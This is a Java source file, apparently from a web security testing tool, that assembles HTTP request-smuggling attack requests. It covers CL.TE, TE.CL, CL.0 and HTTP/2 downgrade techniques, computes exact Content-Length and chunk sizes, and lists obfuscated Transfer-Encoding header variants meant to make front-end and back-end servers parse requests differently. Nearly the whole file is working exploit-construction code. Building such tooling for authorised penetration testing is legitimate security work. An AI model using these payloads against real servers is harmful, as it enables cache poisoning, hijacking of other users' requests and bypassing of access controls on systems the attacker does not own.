package com.ccs.sprig.core.smuggle;

import java.nio.charset.StandardCharsets;
import java.util.Arrays;
import java.util.Collections;
import java.util.List;
import java.util.Locale;

/**
 * Builds request-smuggling test requests with correct lengths, for the Repeater's raw mode.
 * The output is text with CRLF line breaks; nothing here sends anything.
 */
public final class Smuggling {
    public static final int MAX_PREFIX = 64 * 1024;

    public enum Technique {
        /** Front end honours Content-Length, back end honours Transfer-Encoding. */
        CL_TE("HTTP/1.1"),
        /** Front end honours Transfer-Encoding, back end honours Content-Length. */
        TE_CL("HTTP/1.1"),
        /** Back end ignores Content-Length on this endpoint; a follow-up request shares the connection. */
        CL_0("HTTP/1.1"),
        /** HTTP/2 front end downgrades and trusts the supplied content-length. */
        H2_CL("HTTP/2"),
        /** HTTP/2 front end downgrades and forwards transfer-encoding. */
        H2_TE("HTTP/2");
        public final String protocol;
        Technique(String protocol) { this.protocol = protocol; }
    }

    /** Transfer-Encoding spellings that front and back ends are known to parse differently. "\n" separates lines. */
    public static final List<String> TE_VARIANTS = Collections.unmodifiableList(Arrays.asList(
            "Transfer-Encoding: chunked",
            "Transfer-Encoding: chunked\nTransfer-encoding: x",
            "Transfer-Encoding: xchunked",
            "Transfer-Encoding : chunked",
            "Transfer-Encoding:\tchunked",
            " Transfer-Encoding: chunked",
            "X: X\nTransfer-Encoding: chunked"));

    private Smuggling() { }

    /**
     * @param host     value for the Host header
     * @param path     request target of the carrier request
     * @param prefix   the text to smuggle; editor line breaks are sent as CRLF
     * @param teHeader one of {@link #TE_VARIANTS} or a custom header line; ignored where no Transfer-Encoding is used
     */
    public static String build(Technique technique, String host, String path, String prefix, String teHeader) {
        if (host == null || host.isEmpty() || host.length() > 255 || host.indexOf('\r') >= 0 || host.indexOf('\n') >= 0) throw new IllegalArgumentException("Host is required");
        if (path == null || !path.startsWith("/") || path.indexOf(' ') >= 0 || path.indexOf('\r') >= 0 || path.indexOf('\n') >= 0) throw new IllegalArgumentException("Path must start with / and hold no spaces");
        if (prefix == null || prefix.isEmpty() || prefix.length() > MAX_PREFIX) throw new IllegalArgumentException("Smuggled text must hold 1 to " + MAX_PREFIX + " characters");
        String smuggled = crlf(prefix), te = crlf(teHeader == null || teHeader.trim().isEmpty() ? TE_VARIANTS.get(0) : teHeader);
        String type = "Content-Type: application/x-www-form-urlencoded\r\n";
        switch (technique) {
            case CL_TE: {
                String body = "0\r\n\r\n" + smuggled;
                return "POST " + path + " HTTP/1.1\r\nHost: " + host + "\r\n" + type + "Content-Length: " + bytes(body) + "\r\n" + te + "\r\n\r\n" + body;
            }
            case TE_CL: {
                String size = Integer.toHexString(bytes(smuggled)).toLowerCase(Locale.ROOT);
                // The back end reads only the chunk-size line as the body; the rest stays queued as the next request.
                return "POST " + path + " HTTP/1.1\r\nHost: " + host + "\r\n" + type + "Content-Length: " + (size.length() + 2) + "\r\n" + te + "\r\n\r\n"
                        + size + "\r\n" + smuggled + "\r\n0\r\n\r\n";
            }
            case CL_0:
                return "POST " + path + " HTTP/1.1\r\nHost: " + host + "\r\n" + type + "Connection: keep-alive\r\nContent-Length: " + bytes(smuggled) + "\r\n\r\n" + smuggled
                        + "GET / HTTP/1.1\r\nHost: " + host + "\r\n\r\n";
            case H2_CL:
                return "POST " + path + " HTTP/2\r\nHost: " + host + "\r\n" + type + "Content-Length: 0\r\n\r\n" + smuggled;
            case H2_TE:
                return "POST " + path + " HTTP/2\r\nHost: " + host + "\r\n" + type + "Transfer-Encoding: chunked\r\n\r\n0\r\n\r\n" + smuggled;
            default: throw new IllegalArgumentException("Unknown technique");
        }
    }

    static String crlf(String text) { return text.replace("\r\n", "\n").replace("\n", "\r\n"); }
    private static int bytes(String text) { return text.getBytes(StandardCharsets.ISO_8859_1).length; }
}
